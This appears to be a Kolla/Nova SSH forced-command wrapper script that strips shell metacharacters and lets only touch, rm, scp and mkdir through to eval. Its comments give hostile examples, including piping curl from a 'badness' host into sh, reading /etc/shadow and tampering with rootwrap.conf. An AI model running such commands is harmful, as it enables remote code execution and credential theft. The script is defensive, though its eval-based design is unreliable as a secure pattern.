#!/bin/bash

date=$(date)
defang(){
  # remotefs in nova never uses multiple commands, if/for/while/do statements,
  # && or || operations, or env vars.  It always passes fully formed single
  # commands. So run through the many different ways in which people could
  # possibly execute additional commands besides the very first allowed
  # commands, IE try to prevent things like:
  #  touch asdf; curl http://badness | sh
  #  touch asdf && curl http://badness | sh
  #  mkdir /bad/path || cat /etc/shadow
  #  touch asdf; echo "stuff to allow passwd" >> /etc/nova/rootwrap.conf;
  #   nova-rootwrap /etc/nova/rootwrap.conf passwd nova < "password /n password"
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/';'.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'&'.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'|'.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'$'.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'`'.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'('.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'<'.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'>'.*//)
    SSH_ORIGINAL_COMMAND=$(echo "$SSH_ORIGINAL_COMMAND" | sed s/'['.*//)
    echo "$date - Defanged command we are asked to run: $SSH_ORIGINAL_COMMAND" >> /var/log/kolla/nova/nova-ssh.log
}
defang
# Do some shell magic to reset the arguments to those that are contained in
# $SSH_ORIGINAL_COMMAND (which comes as an ENV var from sshd), since we are
# essentially doing an forced command
set -- $SSH_ORIGINAL_COMMAND
case "$1" in
    "touch")
        eval "$@"
        ;;
    "rm")
        eval "$@"
        ;;
    "scp")
        eval "$@"
        ;;
    "mkdir")
        eval "$@"
        ;;
    *)
        echo "$date - invalid remotefs command found: $SSH_ORIGINAL_COMMAND" >> /var/log/kolla/nova/nova-ssh.log
        exit 2
        ;;
esac
